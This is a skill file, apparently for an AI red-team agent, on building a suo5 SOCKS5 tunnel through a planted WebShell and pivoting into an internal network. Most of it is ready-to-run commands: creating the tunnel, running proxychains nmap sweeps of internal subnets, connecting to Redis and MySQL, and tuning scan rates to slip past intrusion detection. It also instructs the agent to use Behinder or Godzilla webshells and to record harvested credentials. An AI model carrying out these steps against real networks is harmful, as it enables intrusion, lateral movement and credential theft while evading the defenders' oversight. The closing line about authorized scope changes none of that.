---
name: suo5-tunnel
description: "Build a SOCKS5 tunnel over WebShell/HTTP with suo5 and proxy internal-network traffic out (the core internal-breach tool)"
whenToUse: You already own a machine (WebShell/RCE) and need to get into the internal network to scan and move laterally
role: internal
enabled: true
---

# suo5 internal-network tunnel

> **This is the only standard channel into the internal network**: after getting a WebShell/RCE you **must** first build a socks5 tunnel with suo5,
> register the tunnel (`redteam_tunnel_add` kind=suo5) and prove with `redteam_session_check` that it really works,
> and only then talk about internal mapping and lateral movement. **Without a tunnel, do not hand-roll internal probing scripts** — hand-rolling is slow and easily kills the entry point.
> The WebShell at the tunnel entrance must be a Behinder/Godzilla shell (see skill `webshell-toolkit`), otherwise the user cannot reuse it.

Binary: `$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64` (v2.2.0, static Go, no dependencies)

## Building the tunnel
```bash
SUO5=$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64

# 1) Use a WebShell as the tunnel endpoint (HTTP type)
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 -m socks5

# 2) When authentication is needed
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 --auth user:pass

# 3) HTTP proxy only (some tools only support an http proxy)
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:8081 -m http
```
Parameter quick reference: `-t` target shell URL, `-l` local listener, `-m socks5|http`, `--auth user:pass`, `-r` reconnect interval, `--debug` to see traffic.

## Working inside the internal network through the tunnel
```bash
# curl over socks5
curl -s --socks5 127.0.0.1:1080 http://10.0.0.5:8080/ -I

# nmap must use -sT (full connect) + proxychains, or --proxies directly (newer versions)
proxychains4 -q nmap -sT -Pn -p 22,80,445,3389,3306,6379,8080 10.0.0.0/24 -oN runs/internal-nmap.txt

# Databases / middleware
proxychains4 -q redis-cli -h 10.0.0.6 -p 6379 info
proxychains4 -q mysql -h 10.0.0.7 -u root -p --connect-timeout=5

# Browsing/API testing through the tunnel
curl -s --socks5 127.0.0.1:1080 "http://10.0.0.8:8080/api/user/1" -H "Cookie: JSESSIONID=..."
```

## Internal scanning cadence (avoid alerts)
- Do `/24` liveness probing first (`nmap -sn` through the tunnel or ICMP), then common ports on the live hosts.
- Drop the rate to `-T2 --max-rate 50` to avoid triggering IDS.
- Register every newly discovered asset with `redteam_asset_add` (it creates C segments per /24 automatically), and mark `provenance="active"`, `tool="suo5+nmap"`.

## Recording
- **Register the moment it is up (mandatory)**: `redteam_tunnel_add` (`kind=suo5`, `listen=127.0.0.1:1080`, `entry=<WebShell URL>`, `reach=reachable subnet`, `command=full startup command`), with `webshell_id` pointing at the matching WebShell record; then measure connectivity with `redteam_session_check` and only continue once status=active.
- Write the tunnel itself with `redteam_chain_add` (stage=pivot, detail holding the tunnel endpoint and local port).
- Record every internal asset, every successful login and every credential separately (asset/access/credential).
- If the tunnel drops, mark it down with `redteam_tunnel_update`; do not leave a tunnel that "looks like it is running but does not work" for later roles to trip over.

## Cautions
- Clean up the tunnel endpoint file when done, as needed, restoring the target to its original state.
- Free public proxies are not suitable for carrying a tunnel; suo5 goes through the target's own WebShell and needs no extra proxy.
- Use only within the authorized scope.
